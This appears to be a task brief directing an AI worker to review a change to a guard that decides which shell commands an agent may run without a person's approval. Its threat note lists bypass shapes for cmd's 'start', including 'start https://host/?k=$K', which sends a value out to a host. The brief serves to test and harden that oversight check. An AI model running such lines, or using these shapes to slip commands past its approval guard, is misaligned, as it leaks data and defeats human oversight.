# 366: review of brief 356 (seven kept tests; cmd's `start`; the guard's check list)

You are a worker. Your rules are `.claude/agents/reviewer.md` and "Rules for every thread" in `CLAUDE.md`. This file is the whole job.

- **Tier:** 3: the guard's command reader, and tests whose expected verdict changed
- **Way of working:** turn-based, one turn
- **Runs on:** Sonnet 5.6 (`claude-sonnet-5-6`), high effort, local, own worktree (a different model from the builder's Opus 5.5; Windows paths and Git's bash)
- **Base:** `origin/room/356-seven-kept-tests-that-fail-on-main-g4wc`. The work under review: `git diff 728e4d16e22 origin/room/356-seven-kept-tests-that-fail-on-main-g4wc -- joybot-engine`. It is **not merged**; it is merged only after this review
- **Approach first:** no

## Goal

Say whether brief 356 may be merged. It adds one word (`start`) to `handed._ONLY_RUNS`, changes the expected verdict of five kept tests or lines, adds two small files to a test's folder, and makes the guard's check list a file kept true by a test. Two risks: a line that asked before and goes now, and a test bent to pass. The two questions of the standard, a sentence each.

## Read first

- `docs/process/briefs/356-seven-kept-tests-that-fail-on-main.md` on that branch: brief, Approach, Report
- `docs/decisions/ledger.md`, 31 December 2026 and 1 January 2027
- `docs/process/known-issues.md`, "Seven kept tests fail on `main`"
- `joybot-engine/addon/joybot/handed.py`: `_ONLY_RUNS`, `_handed`, `_handed_on`, `program`, and every place that reads `only_runs`
- `docs/process/briefs/355-review-of-sends-beyond-351.md`, Report: the bar and the way of probing

## In scope

"Report" in this file. Throwaway probe files in your worktree, removed before you finish.

## Not in scope

Changing any code or test. The engine's folders. Holes that are the same on `main` and that this change does not make worse: name them in a line, no more.

## Constraints

- Judge every line at the hook (`engine.tool("terminal", {"command": line})`, with `world`, `engine`, `_stand_343`, `_PLACES`, `_PLACES_AND_A_LOOP` of `test_guard_hooks.py`) or with `handed.reading`; never run a line. Nothing reaches the network.
- **A differential run of old code against new:** the same lines through the code at `728e4d16e22` (from `git show` into a scratch folder outside the repository) and through the branch. At least 10,000 made lines that hold `start` with its switches, a program, a script, an address, a file that a part of the line before or after it writes, joined by `;`, `&&`, `&`, `|` and a new line, in bash, `cmd //c` and PowerShell. Every line that asked and goes now is a finding or is shown to be harmless, by shape.
- Change nothing shared by the whole Windows session or computer. Never read, copy or print the data folder; the tests' made-up world is the only data.
- One test run at a time on this computer: single files. Activate the tools from PowerShell with `. .\activate.ps1`; install nothing. Never push to `main`.

## Threat note

Look hardest for:

- **`start` that does more than run what it hands on:** `start` returns at once, so a program it opened may write a file while the rest of the line runs (`start ./tool.exe; bash made.sh`, `start /b node write.js & build.cmd`); `/wait`, `/d DIR`, a title in quotes that is really the program, a title left out, `start` with only switches.
- **Another `start`:** a file of the project named `start`, `./start`, `start.sh`, `start.cmd` or `start.exe`, which `program()` may read as cmd's own; a function or an alias named `start` on the same line; PowerShell's `start` (`Start-Process`) with `-ArgumentList`, `-Verb`, `-RedirectStandardOutput FILE` (it writes a file).
- **What a person's press opens:** `start AGENTS.md`, `start https://host/?k=$K`, `start "" "\\server\share\x"`, `start file.bat`: the verdict at `728e4d16e22` and now.
- **The seven expectations:** for each, that the new one is what a ruling or an approved brief says (name it), that the person is still asked where the test says so, and that the test would fail if the guard let the line go.
- **`test_guard_files.py`:** a test file that judges a line and is not found: one that loads a module without `part()`, through a helper that is not named `test_*`, or that names the tool by a variable. Try three made-up files. The five tests on record as failing only under load are to be in the note at the top of `guard_files.txt` (two in `test_history_watch.py` and `test_sent_files.py` seem to be missing).

## Skills to load

`agent-skills:security-and-hardening`, `agent-skills:doubt-driven-development`.

## Done when

"Report" holds, 45 lines at most: the verdict (merge, merge with should-fix, or block: a road that asked before and goes now, or a test bent to pass); each finding with the exact line, the verdict it gets now, the one it got at `728e4d16e22`, and the one it should get, and where; every changed expectation of an existing test, named and judged; how many lines the differential run held and how many flipped each way; what you did not check. Commit only the Report on your own branch and push it.

## Stop and report if

- a secret or a permission is needed
- the code does not import

## Report

(The worker writes this.)

## Verification

(The orchestrator writes this.)
